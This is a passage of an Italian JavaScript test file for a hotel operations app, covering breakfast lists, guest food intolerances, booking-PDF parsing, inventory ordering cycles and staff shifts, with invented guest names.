  var sab = new Date(2026, 10, 21, 12), mer = new Date(2026, 10, 18, 12);
  var arch = ['2026-11-02', '2026-11-09', '2026-11-16'];
  var tutto = { archivio: arch, settimana: '2026-11-16', consumi: { sa: ['20/11/2026'], bh: ['20/11/2026'], ar: ['20/11/2026'], sb: ['20/11/2026'] }, recensioni: [], dvr: {} };
  var v = function (d, o) { return _msDaSistemare(d, o).map(function (x) { return x.testo; }).join(' | '); };
  ok('sabato senza planning della prossima: in rosso', _msDaSistemare(tutto, sab)[0] && _msDaSistemare(tutto, sab)[0].col + ' ' + /23\/11–29\/11/.test(_msDaSistemare(tutto, sab)[0].testo), 'red true');
  ok('giovedì e venerdì nemmeno (il turno esce di sabato, 03/12/2026)', v(Object.assign({}, tutto, { consumi: {} }), new Date(2026, 10, 19, 12)) + '|' + v(Object.assign({}, tutto, { consumi: {} }), new Date(2026, 10, 20, 12)), '|');
  ok('domenica sì, in rosso', _msDaSistemare(tutto, new Date(2026, 10, 22, 12))[0].col, 'red');
  ok('mercoledì non se ne chiede conto',              v(Object.assign({}, tutto, { consumi: {} }), mer), '');
  ok('caricato il planning della prossima: niente',  v(Object.assign({}, tutto, { settimana: '2026-11-23' }), sab), '');
  ok('una settimana mancante in archivio',            /Manca la settimana del 09\/11/.test(v(Object.assign({}, tutto, { archivio: ['2026-11-02', '2026-11-16'], settimana: '2026-11-23' }), sab)), true);
  var c = JSON.parse(JSON.stringify(tutto)); c.settimana = '2026-11-23'; c.consumi.sb = ['19/11/2026']; c.consumi.bh = ['19/11/2026'];
  var r = _msDaSistemare(c, sab);
  ok('consumi di ieri mancanti: Compass e Compass OPS separati', r.map(function (x) { return x.modulo + ':' + x.testo.split(': ')[1]; }).join(), 'Compass:Boutique,Compass OPS:Santa Brigida');
  ok('la riga di Compass OPS apre l\'app',             r[1].app, 'bg-url-input');
  var rec = Object.assign({}, tutto, { settimana: '2026-11-23', recensioni: [{ p: 'sl', ts: +new Date(2026, 10, 9, 12) }, { p: 'sa', ts: +new Date(2026, 10, 19, 12) }] });
  ok('recensione senza risposta da 12 giorni: scade fra 3', v(rec, sab), '1 recensione Booking senza risposta, la prima scade fra 3 giorni');
  ok('e porta alla sua struttura',                    _msDaSistemare(rec, sab)[0].vista, 'recensioni-sl');
  ok('contratti DVR',                                 v(Object.assign({}, tutto, { settimana: '2026-11-23', dvr: { scaduti: 1, inScadenza: 2 } }), sab), '1 contratto scaduto da rinnovare | 2 contratti in scadenza entro 30 giorni');
  var ops = _miniappOpsRighe({ consumi: [{ hotel: 'ar', data: '20/11/2026' }, { hotel: 'sb', data: '19/11/2026' }] }, { ts: +new Date(2026, 10, 21, 11, 30), chi: 'resident' }, sab);
  ok('Compass OPS: Art Resort aggiornato, Santa Brigida in arancio', /ms-ops-r">[^]*?Art Resort[^]*?ieri \(20\/11\)/.test(ops) && /ms-ops-amber"><span class="ms-ops-k">Consumi Santa Brigida[^]*?manca ieri/.test(ops), true);
  ok('Compass OPS: interruttore della Turnazione',   /miniappToggleTurnazione\(\)/.test(ops), true);
  ok('l\'interruttore scrive una chiave qm_, non bg_', /kvSetMano\('qm_bg_turnazione'/.test(String(miniappToggleTurnazione)), true);
  ok('Da sistemare sta in Agenda, non in Applicazioni', /id==='agenda'\)\{try\{agLoad\(\);\}catch\(e\)\{\}try\{miniappRenderDaSistemare\(\)/.test(String(setView)) && !/miniappRenderDaSistemare/.test(String(miniappRender)) && !/miniappRenderSalute/.test(String(miniappRender)), true);
  ok('Stato del sistema ha la sua vista',              /if\(id==='sistema'\)\{try\{miniappRenderSalute\(\)/.test(String(setView)), true);
})();

sez('Colazione Booking.com: solo colazione inclusa, decide il trattamento (22/11/2026)');
(function () {
  // Nomi inventati.
  var P = [
    { ospite: 'Rossi Anna', alloggio: 'AS_LIB / AS Suite', arrivo: '2026-11-20', partenza: '2026-11-24', tratt: 'RO', origine: 'Booking.com' },
    { ospite: 'Bianchi Luca', alloggio: '206 / PC Doppia', arrivo: '2026-11-20', partenza: '2026-11-24', tratt: 'BB', origine: 'Booking.com' },
    { ospite: 'Verdi Sara', alloggio: 'Art 3 / AS Superior', arrivo: '2026-11-20', partenza: '2026-11-24', tratt: 'BB', origine: 'Booking.com' },
    { ospite: 'Neri Paolo', alloggio: 'Art 4 / AS Superior', arrivo: '2026-11-20', partenza: '2026-11-24', tratt: 'RO', origine: 'Booking.com' }
  ].map(function (p) { var c = _prenCamera(p.alloggio); return Object.assign({}, p, { camera: c.camera, tipo: c.tipo, pax: 2, struttura: _prenStruttura(p.alloggio), stato: '', codice: '' }); });
  ok('AS_LIB si chiama Liborio', P[0].camera, 'Liborio');
  ok('e resta San Liborio',      P[0].struttura, 'SL');
  var ad = _prenArriviData(P, '2026-11-22');
  ok('le fermate portano il trattamento', ad.fermate.map(function (f) { return f.trattamento; }).join(), 'RO,BB,BB,RO');
  var dentro = ad.fermate.filter(_bkfConColazione).map(function (f) { return f.camera; }).join();
  ok('a colazione solo chi ha la colazione inclusa', dentro, '206,Art 3');
  ok('206 con la colazione: c\'è (decide il trattamento)', _bkfConColazione({ camera: 'Liborio', trattamento: 'BB' }) + ' ' + _bkfConColazione({ camera: '206', trattamento: 'RO' }), 'true false');
  ok('Compass filtra la lista con _bkfConColazione', /_bkfConColazione\(r\)/.test(String(bkfBookingRender)), true);
})();

sez('Boutique: letti e bagni si scrivono senza conteggio (25/11/2026)');
(function(){
  // Il QM non poteva salvare la dotazione dei letti: il «Nuovo conteggio» vuole tutti i posti.
  // I letti e bagni allestiti stanno accanto al contratto, si vedono sempre e col lucchetto
  // aperto si scrivono.
  var prima=_bia,sb=_biaDotSblocco;
  _bia={consumi:[],giri:[],conte:[]};
  try{
    _biaDotSblocco=false;
    var riga=function(html,nome){var i=html.indexOf('>'+nome+'</td>');return i<0?'':html.slice(i,html.indexOf('</tr>',i));};
    var h1=_biaContaPannello('bh');
    ok('senza conteggio i letti si vedono',        /<td[^>]*>20<\/td>/.test(riga(h1,'Lenzuola matrimoniali')), true);
    ok('federe: 42',                               /<td[^>]*>42<\/td>/.test(riga(h1,'Federe')), true);
    ok('lucchetto chiuso: nessuna casella',        /biaSetDot\('[^']*','allestimento'/.test(h1), false);
    _biaDotSblocco=true;
    var h2=_biaContaPannello('bh');
    ok('lucchetto aperto: la casella dei letti',   /onchange="biaSetDot\('Lenzuolo matrimoniale','allestimento',this.value\)"/.test(h2), true);
    ok('e quella del contratto',                   /onchange="biaSetDot\('Lenzuolo matrimoniale','contratto',this.value\)"/.test(h2), true);
    ok('la casella parte dal valore attuale',      /value="20" onchange="biaSetDot\('Lenzuolo matrimoniale','allestimento'/.test(h2), true);
    // Quello che si scrive dalla pagina vince sul valore di partenza.
    _bia.dotazione={bh:{'Lenzuolo matrimoniale':{allestimento:22}}};
    ok('scritto dalla pagina: vale quello',        _biaDotLetti('bh','Lenzuolo matrimoniale'), 22);
    ok('le altre voci restano',                    _biaDotLetti('bh','Federa'), 42);
  }finally{_bia=prima;_biaDotSblocco=sb;}
})();

sez('Prenotazioni: nomi andati a capo a metà parola (22/11/2026)');
(function () {
  // Nomi inventati. Una prenotazione su due righe, come la scrive il PMS.
  function riga(y, pezzi) { return pezzi.map(function (p) { return { s: p[0], x: p[1], y: y, sp: p[2] }; }); }
  function pren(nome1, nome2, sp1, x2, cod1, cod2) {
    return riga(500, [[nome1, 10, sp1], ['20/11/2026', 165, false], ['23/11/2026', 218, false], ['Art 7 / AS', 302, false], ['2', 360, false], ['Valido', 390, false], [cod1, 470.6, false], ['BB', 565, false], ['Booking.co', 597, false]])
      .concat(riga(492, [[nome2, x2, false], [cod2, 470.6, false], ['m', 597, false]]));
  }
  var a = _prenParse(pren('TESTAROSSI', 'NA PAOLA', false, 10, 'ABC1234', 'XYZ9'))[0];
  ok('parola spezzata: si riattacca',              a.ospite, 'TESTAROSSINA PAOLA');
  ok('anche l\'origine «Booking.co» + «m»',         a.origine, 'Booking.com');
  ok('spazio in fondo alla riga: due parole',      _prenParse(pren('VERDI', 'ANNA', true, 10, 'A', 'B'))[0].ospite, 'VERDI ANNA');
  ok('riga sotto spostata di uno spazio: due parole', _prenParse(pren('BIANCHETTO', 'LUCIA', false, 11.73, 'A', 'B'))[0].ospite, 'BIANCHETTO LUCIA');
  ok('spazio sparito ma parola intera sotto: due parole', _prenParse(pren('BIANCHETTO', 'LUCIA', false, 10, 'A', 'B'))[0].ospite, 'BIANCHETTO LUCIA');
  ok('PDF letto senza spazi noti: come prima',     _prenParse(pren('TESTAROSSI', 'NA PAOLA', undefined, 10, 'A', 'B'))[0].ospite, 'TESTAROSSI NA PAOLA');
  ok('spazi finali allineati al testo',            JSON.stringify(_prenSpaziFinali(['VERDI', '', 'ANNA'], ['VERDI ', 'ANNA'])), '[true,false]');
  ok('se non si allineano: nessuna ipotesi',       _prenSpaziFinali(['VERDI', 'ANNA'], ['VERDI ']), null);
  ok('il PDF chiede gli spazi alle istruzioni di disegno', /getOperatorList\(\)[\s\S]{0,400}_prenSpaziFinali/.test(String(prenHandlePdf)), true);
  ok('stesso codice con o senza lo spazio di prima', _prenStessa({ codice: 'ABC1234 XYZ9' }, { codice: 'ABC1234XYZ9' }), true);
})();

sez('Intolleranze anche da Compass (22/11/2026)');
(function () {
  // Nomi inventati.
  ok('elenco condiviso con fusione a tre',        Array.isArray(QM_ELENCHI_CONDIVISI.qm_bkf_intolleranze), true);
  ok('salvataggio con _qmElencoSalva',             /_qmElencoSalva\(BKF_INT_KEY/.test(String(_bkfIntScrivi)), true);
  ok('nella copia di sicurezza',                   QM_BACKUP_FISSE.indexOf('qm_bkf_intolleranze') >= 0, true);
  var prima = localStorage.getItem('qm_bkf_intolleranze');
  localStorage.setItem('qm_bkf_intolleranze', JSON.stringify([
    { id: 'x1', camera: 'Art 3', testo: 'Senza <b>glutine</b>', pax: 2, fino: '2026-11-24' },
    { id: 'x2', camera: '205', testo: 'Lattosio', pax: 1, fino: '2026-11-20' }]));
  var h = _bkfIntHtml(new Date(2026, 10, 22, 12));
  ok('quella scaduta non si vede',                 /Lattosio/.test(h), false);
  ok('quella valida sì, coi coperti',              /Senza &lt;b&gt;glutine&lt;\/b&gt;/.test(h) && /2 coperti/.test(h), true);
  if (prima == null) localStorage.removeItem('qm_bkf_intolleranze'); else localStorage.setItem('qm_bkf_intolleranze', prima);
})();
(function () {
  var prima = BKF_ROOM_INFO;
  var dd = function (k) { var d = new Date(); d.setDate(d.getDate() + k); return d.getDate() + '/' + (d.getMonth() + 1); };
  BKF_ROOM_INFO = {
    '206': [{ camera: '206', nome: 'Bianchi Luca', checkout: dd(2), tipo: 'fermata' }],
    'Art 3': [{ camera: 'Art 3', nome: 'Verdi Sara', checkout: dd(1), tipo: 'arrivo' }],
    'Art 4': [{ camera: 'Art 4', nome: 'Neri Paolo', checkout: dd(0), tipo: 'partenza' }],
    'Art 5': [{ camera: 'Art 5', nome: 'Gialli Ugo', checkout: dd(-1), tipo: 'partenza' }]
  };
  // 30/12/2026: a cavallo di Capodanno «1/1» era gennaio passato e l'ospite risultava già partito.
  (function () {
    var f = function (s, a, me, g) { return _bkfIntIso(_bkfParseShortDate(s, new Date(a, me - 1, g, 9))); };
    ok('date brevi a cavallo di Capodanno: l\'anno più vicino', [f('1/1', 2026, 12, 30), f('30/12', 2027, 1, 2), f('20/11', 2026, 12, 30), f('3/7', 2026, 7, 1), f('1/1/2026', 2026, 12, 30)].join(), '2027-01-01,2026-12-30,2026-11-20,2026-07-03,2026-01-01');
  })();
  // 02/12/2026, QM: «anche se in checkout fanno colazione» — chi parte oggi si sceglie.
  ok('si sceglie anche chi e\' in check out oggi', _bkfIntCamere().map(function (c) { return c.camera; }).join(), '206,Art 3,Art 4');
  ok('chi e\' in check out vale fino a oggi',       _bkfIntCamere().filter(function (c) { return c.camera === 'Art 4'; })[0].fino, _bkfIntIso((function(){var d=new Date();d.setHours(0,0,0,0);return d;})()));
  BKF_ROOM_INFO = prima;
})();

// 02/12/2026, QM: «il giorno del check-in inutile segnalare l'intolleranza, solo nei giorni in
// cui fanno colazione, incluso il giorno del check-out». Nomi inventati.
sez('Intolleranze: solo nei giorni di colazione (non il check-in, si il check-out)');
(function () {
  var prima = localStorage.getItem('qm_bkf_intolleranze'), ri = BKF_ROOM_INFO;
  BKF_ROOM_INFO = { '207': [{ camera: '207', nome: 'Rosa Elena', checkin: '10/12/2026', checkout: '12/12/2026', tipo: 'arrivo' }] };
  localStorage.setItem('qm_bkf_intolleranze', JSON.stringify([
    { id: 'n1', camera: 'Art 2', testo: 'Senza glutine', pax: 1, fino: '2026-12-12', dal: '2026-12-11' },
    { id: 'v1', camera: '207', testo: 'Lattosio', pax: 2, fino: '2026-12-12' }]));
  try {
    ok('la voce nuova porta il suo primo giorno',     _bkfIntDal({ dal: '2026-12-11', fino: '2026-12-12' }), '2026-12-11');
    ok('la vecchia lo prende dalla prenotazione',     _bkfIntDal({ camera: '207', fino: '2026-12-12' }), '2026-12-11');
    ok('senza prenotazione: vale subito, come prima', _bkfIntDal({ camera: '999', fino: '2026-12-12' }), '');
    ok('un inizio dopo la fine non la nasconde',      _bkfIntDal({ dal: '2027-12-11', fino: '2026-12-12' }), '');
    var ci = _bkfIntHtml(new Date(2026, 11, 10, 12)), mezzo = _bkfIntHtml(new Date(2026, 11, 11, 12)), co = _bkfIntHtml(new Date(2026, 11, 12, 12));
    ok('giorno del check-in: non conta',              /· 0 coperti/.test(ci), true);
    ok('giorno del check-in: si vede spenta, «salvata»', /opacity:\.55[\s\S]*Lattosio[\s\S]*salvata · a colazione dal 11\/12, fino al 12\/12/.test(ci), true);
    ok('il giorno dopo: tutte e due a colazione',     /· 3 coperti/.test(mezzo) && !/opacity:\.55/.test(mezzo), true);
    ok('giorno del check-out: ancora a colazione',    /· 3 coperti/.test(co), true);
    // Date nel futuro: _bkfIntCamere scarta chi è già partito rispetto a oggi (il test invecchiava il 13/12/2026).
    BKF_ROOM_INFO = { '207': [{ camera: '207', nome: 'Rosa Elena', checkin: '10/12/2099', checkout: '12/12/2099', tipo: 'arrivo' }] };
    var cam = _bkfIntCamere().filter(function (c) { return c.camera === '207'; })[0];
    ok('scegliendo la camera si salva il primo giorno', cam && cam.dal, '2099-12-11');
  } finally {
    BKF_ROOM_INFO = ri;
    if (prima == null) localStorage.removeItem('qm_bkf_intolleranze'); else localStorage.setItem('qm_bkf_intolleranze', prima);
  }
})();

// 12/12/2026, QM: intolleranze con un tocco — camera già scelta, scelte pronte, riga
// spenta che dice «salvata · a colazione da domani». Nomi inventati.
sez('Intolleranze con un tocco (12/12/2026)');
(function () {
  var prima = localStorage.getItem('qm_bkf_intolleranze'), ri = BKF_ROOM_INFO, f = _bkfIntForm, c0 = _bkfIntCam;
  var dd = function (k) { var d = new Date(); d.setDate(d.getDate() + k); return d.getDate() + '/' + (d.getMonth() + 1) + '/' + d.getFullYear(); };
  var iso = function (k) { var d = new Date(); d.setHours(0, 0, 0, 0); d.setDate(d.getDate() + k); return _bkfIntIso(d); };
  BKF_ROOM_INFO = { '206': [{ camera: '206', nome: 'Bianchi Luca', checkin: dd(-1), checkout: dd(2) }],
                    'Art 3': [{ camera: 'Art 3', nome: 'Verdi Sara', checkin: dd(0), checkout: dd(3) }] };
  localStorage.setItem('qm_bkf_intolleranze', JSON.stringify([
    { id: 'q1', camera: 'Art 3', testo: 'Vegano', pax: 1, dal: iso(1), fino: iso(3) }]));
  try {
    ok('scelte e testo libero insieme',            _bkfIntTesto(['Senza glutine', 'Vegano'], '  noci '), 'Senza glutine, Vegano, noci');
    ok('solo testo libero',                         _bkfIntTesto([], 'noci'), 'noci');
    ok('niente scelto: vuoto, non si salva',        _bkfIntTesto([], '  '), '');
    ok('apice nella camera non rompe l\'onclick',   /'/.test(_bkfIntArg("Art 3'x")), false);
    ok('la riga spenta dice «da domani»',           _bkfIntDopoTesto({ dal: iso(1), fino: iso(3) }).indexOf('salvata · a colazione da domani') === 0, true);
    _bkfIntForm = true; _bkfIntCam = 'Art 3';
    var h = _bkfIntHtml(new Date());
    ok('toccando la camera arriva già scelta',      /value="1" selected>Art 3/.test(h), true);
    ok('le scelte pronte ci sono',                  BKF_INT_SCELTE.every(function (t) { return h.indexOf('data-t="' + t + '"') >= 0; }), true);
    ok('oggi (check-in) la riga spenta è «salvata»', /salvata · a colazione da domani/.test(h), true);
  } finally {
    BKF_ROOM_INFO = ri; _bkfIntForm = f; _bkfIntCam = c0;
    if (prima == null) localStorage.removeItem('qm_bkf_intolleranze'); else localStorage.setItem('qm_bkf_intolleranze', prima);
  }
})();

sez('San Liborio mai nella colazione (22/11/2026)');
ok('Compass non lo mette nello snapshot della colazione', /if\(\/LIB\/i\.test\(c\)\)return;/.test(String(bkfRoomInfoBuild)), true);


// Inventari e Ordini › Stock: ordinare senza sprechi (25/11/2026, QM).
sez('Inventario: ultimo ordine ricevuto, consumo, autonomia, in arrivo, da ordinare');
(function () {
  var D = 86400000, o = Date.now();
  var ord = [
    { wh: 'sa', status: 'ricevuto', ts: o - 40 * D, tsRicevuto: o - 38 * D, items: [{ barcode: 'A', qty: 12, unit: 'fl' }] },
    { wh: 'sa', status: 'ricevuto', ts: o - 10 * D, tsRicevuto: o - 8 * D, items: [{ barcode: 'A', qty: 6, qtyRicevuta: 5, unit: 'fl' }] },
    { wh: 'sa', status: 'ordinato', ts: o - 2 * D, date: '23/11/2026', items: [{ barcode: 'A', qty: 10, unit: 'fl' }, { barcode: 'B', qty: 4 }] },
    { wh: 'sa', status: 'ordinato', ts: o - 1 * D, date: '24/11/2026', items: [{ barcode: 'A', qty: 2 }] },
    { wh: 'sa', status: 'annullato', ts: o, items: [{ barcode: 'A', qty: 99 }] },
    { wh: 'ar', status: 'ricevuto', ts: o, tsRicevuto: o, items: [{ barcode: 'A', qty: 77 }] }];
  var u = _invUltimiOrdini('sa', ord);
  ok('ultimo ordine: il più recente RICEVUTO, con la quantità arrivata', u.A.qty + ' ' + (u.A.ts === o - 8 * D), '5 true');
  ok('ultimo ordine: in arrivo, annullati e altro magazzino non contano', Object.keys(u).join() + ' ' + ('B' in u), 'A false');
  var a = _invInArrivo('sa', ord);
  ok('in arrivo: somma degli ordini aperti del magazzino', a.A.qty + ' ' + a.B.qty, '12 4');
  var bm = [{ barcode: 'A', type: 'init', qty: 10, ts: o - 28 * D }, { barcode: 'A', type: 'out', qty: 7, ts: o - 20 * D }, { barcode: 'A', type: 'out', qty: 7, ts: o - 5 * D }];
  ok('lo Stock usa le distribuzioni e quello in arrivo', /_invProposta\(tip,qty,ia\?ia\.qty:0\)/.test(String(invRenderStock)) && /_invTipicoOrdine\(_invSettimane\(perBc\[bc\],ora\)\)/.test(String(invRenderStock)), true);
})();

// Ricevimento segnato in ritardo (25/11/2026, QM: ordini del 21/09 mai segnati ricevuti).
(function () {
  var ora = new Date(2026, 10, 25, 18, 30).getTime();
  ok('ricezione: data passata = mezzogiorno di quel giorno', new Date(_invTsRicezione('2026-09-21', ora)).toISOString().slice(0, 10) + ' ' + new Date(_invTsRicezione('2026-09-21', ora)).getHours(), '2026-09-21 12');
  ok('ricezione: oggi = adesso', _invTsRicezione('2026-11-25', ora), ora);
  ok('ricezione: mai nel futuro', _invTsRicezione('2027-01-01', ora), ora);
  ok('ricezione: data e stock dalla finestra', /o\.tsRicevuto=tsRic;/.test(String(invOrdersConfirmDDT)) && /qty>0&&allaScorta\)/.test(String(invOrdersConfirmDDT)) && /type:'in',qty,ts:tsRic/.test(String(invOrdersConfirmDDT)), true);
  ok('ricezione: annullandola si toglie anche «senza stock»', /delete o\.tsRicevuto;delete o\.senzaStock;/.test(String(invOrdersUndoReceived)), true);
  {
    // Movimenti: i conteggi dicono quanto mancava, calcolato in ordine di DATA (non di salvataggio).
    const D = 86400000, t0 = Date.UTC(2026, 10, 2, 12);
    const mv = [
      { id: 'c2', barcode: 'X', type: 'init', qty: 5, ts: t0 + 9 * D },   // salvato prima, ma è il più recente
      { id: 'c1', barcode: 'X', type: 'init', qty: 10, ts: t0 },
      { id: 'u1', barcode: 'X', type: 'out', qty: 3, ts: t0 + 2 * D },
      { id: 'e1', barcode: 'X', type: 'in', qty: 1, ts: t0 + 4 * D },
      { id: 'c3', barcode: 'Y', type: 'init', qty: 4, ts: t0 },
      { id: 'c4', barcode: 'Y', type: 'init', qty: 4, ts: t0 + D },
    ];
    const d = _invMovDelta(mv);
    ok('movimenti: primo conteggio senza previsto', 'c1' in d, false);
    ok('movimenti: conteggio = contati − previsti (10−3+1=8, contati 5)', d.c2, -3);
    ok('movimenti: conteggio che torna = 0', d.c4, 0);
    ok('movimenti: elenco in ordine di data', /_invInOrdine\(moves\|\|\[\]\)\.reverse\(\)/.test(String(invRenderMoves)), true);
  }
})();

// Aggiornamenti di giacenza frequenti (25/11/2026, QM): stock e consumi in ordine di data.
(function () {
  var D = 86400000, o = Date.now();
  var cat = { A: { name: 'Prova' } };
  // Conteggio del 10/11 a 8; carico del 21/09 segnato in ritardo (salvato DOPO, con la data vera).
  var mv = [{ barcode: 'A', type: 'init', qty: 20, ts: o - 80 * D }, { barcode: 'A', type: 'out', qty: 3, ts: o - 20 * D },
    { barcode: 'A', type: 'init', qty: 8, ts: o - 15 * D }, { barcode: 'A', type: 'out', qty: 2, ts: o - 5 * D },
    { barcode: 'A', type: 'in', qty: 12, ts: o - 65 * D }];
  ok('stock: un carico vecchio salvato dopo non gonfia il conteggio più recente', invCalcStock(cat, mv).A, 6);
  ok('stock: senza conteggi ogni movimento conta una volta', invCalcStock(cat, [{ barcode: 'A', type: 'in', qty: 5, ts: 1 }, { barcode: 'A', type: 'out', qty: 2, ts: 2 }, { barcode: 'A', type: 'in', qty: 1, ts: 3 }]).A, 4);
  var r = _invRettifiche(mv.filter(function (m) { return m.barcode === 'A'; }));
  ok('rettifiche in ordine di data: il conteggio trova l\'ammanco giusto', JSON.stringify(r.map(function (x) { return x.delta; })), '[-21]');
})();

ok('ricezione in ritardo: la spunta «aggiungi allo stock» non si toglie da sola', /c\.checked=/.test(String(invDDTData)), false);

// Consumi nella misura dell'ordine (25/11/2026, QM): niente decimali a settimana.

// Calendario degli ordini (25/11/2026, QM): venerdì ogni 15 giorni da venerdì 4/12, consegna martedì,
// carrelli mercoledì; l'ordine deve coprire fino alla consegna dopo.
(function () {
  var d = function (y, m, g) { return new Date(y, m - 1, g, 9).getTime(); }, iso = function (x) { return x.getFullYear() + '-' + (x.getMonth() + 1) + '-' + x.getDate(); };
  var c = _invCiclo(d(2026, 11, 25));
  ok('ciclo: dal 25/11 il prossimo ordine è venerdì 4/12', iso(c.ordine) + ' ' + iso(c.consegna) + ' ' + iso(c.carrelli) + ' ' + iso(c.consegnaDopo), '2026-12-4 2026-12-8 2026-12-9 2026-12-22');
  ok('ciclo: copre fino alla consegna dopo', c.copertura + ' ' + c.finoConsegna + ' ' + c.fraGiorni, '27 13 9');
  ok('ciclo: il venerdì dell\'ordine è «oggi»', _invCiclo(d(2026, 12, 4)).fraGiorni + ' ' + iso(_invCiclo(d(2026, 12, 4)).ordine), '0 2026-12-4');
  ok('ciclo: dopo il 4/12 si passa al 18/12 (ogni 15 giorni)', iso(_invCiclo(d(2026, 12, 5)).ordine) + ' ' + iso(_invCiclo(d(2027, 1, 2)).ordine), '2026-12-18 2027-1-15');
  ok('ciclo: «Crea l\'ordine» porta struttura, venerdì e quantità', /wh:_invWh/.test(String(invStockCreaOrdine)) && /qty:it\.dor/.test(String(invStockCreaOrdine)) && /wh\.value=x\.wh/.test(String(_invApriOrdineDaStock)), true);
  ok('ciclo: «Crea l\'ordine» apre la finestra a scheda Ordini ridisegnata', /invSetTab\('orders'\)/.test(String(invStockCreaOrdine)) && /if\(_invOrdineDaStock\)\{const x=_invOrdineDaStock;_invOrdineDaStock=null;_invApriOrdineDaStock\(x\);\}/.test(String(invRenderOrders)), true);
})();

// Aggiorna giacenza visibile nella Stock (23/12/2026, QM).
ok('giacenza detersivi: virgola e zero valgono, testo vuoto e negativi no', [_invQtaLetta('1,5'), _invQtaLetta('0'), _invQtaLetta(' 12 '), _invQtaLetta('12abc'), _invQtaLetta(''), _invQtaLetta('-3')].join('|'), '1.5|0|12|||');
ok('giacenza detersivi: la finestra usa la lettura con la virgola', /_invQtaLetta\(val\)/.test(String(invEditQty)), true);
ok('giacenza detersivi: pulsante, spiegazione e matita nella Stock', [/invGiacenzaVai\(\)/, /id="invGiacenze"/, /inv5-aiuto/, /_invIco\('matita',11\)\}<\/button>/].every(function (r) { return r.test(String(invRenderStock)); }) && /'invGiacenze'/.test(String(invGiacenzaVai)), true);

// Registra scarico dalla scheda Stock (23/12/2026, QM).
(function () {
  var ora = new Date(2026, 11, 23, 9, 30).getTime(), g = function (d) { return new Date(2026, 11, d, 10).getTime(); };
  ok('scarico: oggi = adesso, passato = mezzogiorno, futuro e vuoto no', [_invScarTs('2026-12-23', ora) === ora, new Date(_invScarTs('2026-12-16', ora)).getHours(), _invScarTs('2026-12-24', ora), _invScarTs('', ora)].join(','), 'true,12,,');
  var r = _invScarMovimenti({ a: '2', b: '', c: '0', d: '1,5', e: 'due', f: '-3' }, ora);
  ok('scarico: solo le caselle scritte, virgola compresa', r.moves.map(function (m) { return m.barcode + m.type + m.qty; }).join(' '), 'aout2 dout1.5');
  ok('scarico: testo e negativi segnalati, mai registrati', r.errori.join(','), 'e,f');
  var mv = [{ barcode: 'a', type: 'out', qty: 1, ts: g(8) }, { barcode: 'a', type: 'out', qty: 2, ts: g(15) }, { barcode: 'a', type: 'out', qty: 1, ts: g(16) }, { barcode: 'a', type: 'in', qty: 9, ts: g(16) }, { barcode: 'a', type: 'out', qty: 4, ts: g(22) }];
  var w = _invScarSettimane(mv, ora);
  ok('scarico: settimana prima e già usciti in settimana', [w.prima.a, w.gia.a, w.scorsa].join(','), '3,4,true');
  w = _invScarSettimane(mv.slice(0, 1), ora);
  ok('scarico: settimana saltata, vale l\'ultima con scarichi', w.prima.a + ',' + w.scorsa, '1,false');
  ok('scarico: il magazzino scende', invCalcStock({ a: {} }, [{ barcode: 'a', type: 'init', qty: 6, ts: g(1) }].concat(_invScarMovimenti({ a: '2' }, ora).moves)).a, 4);
  ok('scarico: una bozza scritta blocca il ricaricamento', /_qmOccupato\(\)\|\|_invScarInCorso\(\)/.test(String(qmCheckVersione)), true);
})();

// Consumo a distribuzioni (25/11/2026, QM): una distribuzione a settimana, due per ogni ordine.
(function () {
  var ora = new Date(2026, 10, 25, 10).getTime(), G = 86400000;
  var mer = function (sett) { return new Date(2026, 10, 25 - 7 * sett, 10).getTime(); }; // mercoledì di N settimane fa
  var bm = [{ type: 'init', qty: 20, ts: mer(9) }];
  [8, 7, 6, 5, 4, 3, 2, 1].forEach(function (k, i) { bm.push({ type: 'out', qty: i % 2 ? 0.0001 : 3, ts: mer(k) }); }); // la candeggina: 3 ogni due settimane
  var s = _invSettimane(bm, ora);
  ok('distribuzioni: quanto esce in ogni settimana completa', s.length + ' ' + s.map(function (x) { return Math.round(x); }).join(','), '8 3,0,3,0,3,0,3,0');
  ok('distribuzioni: per un ordine (due settimane) ne escono 3', Math.round(_invTipicoOrdine(s)), 3);
  ok('distribuzioni: un ordine eccezionale non sposta la mediana', _invTipicoOrdine([2, 2, 2, 2, 2, 2, 30, 30]), 4);
  ok('distribuzioni: meno di due settimane di storia, non si sa', _invTipicoOrdine([5]), null);
  ok('distribuzioni: la settimana in corso non conta (distribuzione a metà)', _invSettimane([{ type: 'init', qty: 9, ts: mer(3) }, { type: 'out', qty: 4, ts: ora }], ora).join(','), '0,0,0');
  ok('proposta: tipico − magazzino − in arrivo, per eccesso', _invProposta(6, 2, 1) + ' ' + _invProposta(6, 7, 0) + ' ' + _invProposta(null, 1, 0), '3 0 null');
  ok('lista pronta solo dal giovedì prima dell\'ordine', _invListaPronta({ fraGiorni: 9 }) + ' ' + _invListaPronta({ fraGiorni: 1 }) + ' ' + _invListaPronta({ fraGiorni: 0 }), 'false true true');
})();

// Operativa HKP: sigle doppie a grandezza piena (27/11/2026, il QM: «con doppio nome non ridurre
// la dimensione del font»). Niente più carattere piccolo per .hkx-due: si allarga la colonna.
sez('Operativa HKP: sigle doppie a grandezza piena, colonna allargata');
(function () {
  ok('senza sigle doppie la colonna resta 42 px',      _hkpNLargCol(['TI', 'RO', '', 'CA']), 42);
  ok('una sigla doppia lunga allarga la colonna',      _hkpNLargCol(['TI', 'AM/ANT']) > 42, true);
  ok('la piu\' larga decide',                          _hkpNLargCol(['PA/TI', 'LC/ANU']) >= _hkpNLargCol(['PA/TI']), true);
  ok('la griglia usa la larghezza calcolata',          /(const|var) DW=_hkpNLargCol\(/.test(String(hkpNRenderGrid)), true);
})();

// ── Turno (28/11/2026, QM): Abdelrahim è della reception, Battaglia della colazione, e Anushka e
// Roberta (extra) con la casella bianca non vanno fra chi non è in servizio. ──
sez('Turno: Abdelrahim reception, Battaglia colazione, Anushka e Roberta fuori turno (28/11/2026)');
ok('Battaglia e\' della colazione', DEPTS.bkf.members.indexOf('Battaglia A.') >= 0 && DEPTS.hk.members.indexOf('Battaglia A.') < 0, true);
ok('Battaglia nel gruppo colazione dell\'archivio', _turniGruppoAltri('Battaglia A.'), 1);
(function () {
  // Settimane vecchie con «Abdalla», nuove con «Abdelrahim A.»: nelle statistiche si sommano.
  var arch = {
    '2026-10-26': { dal: '2026-10-26', al: '2026-11-01', ts: 1, giorni: [{ data: '2026-10-28', shifts: { 'Abdalla': 'NC' } }] },
    '2026-11-02': { dal: '2026-11-02', al: '2026-11-08', ts: 2, giorni: [{ data: '2026-11-03', shifts: { 'Abdelrahim A.': 'NG', 'EXTRA A': '' } }] } };
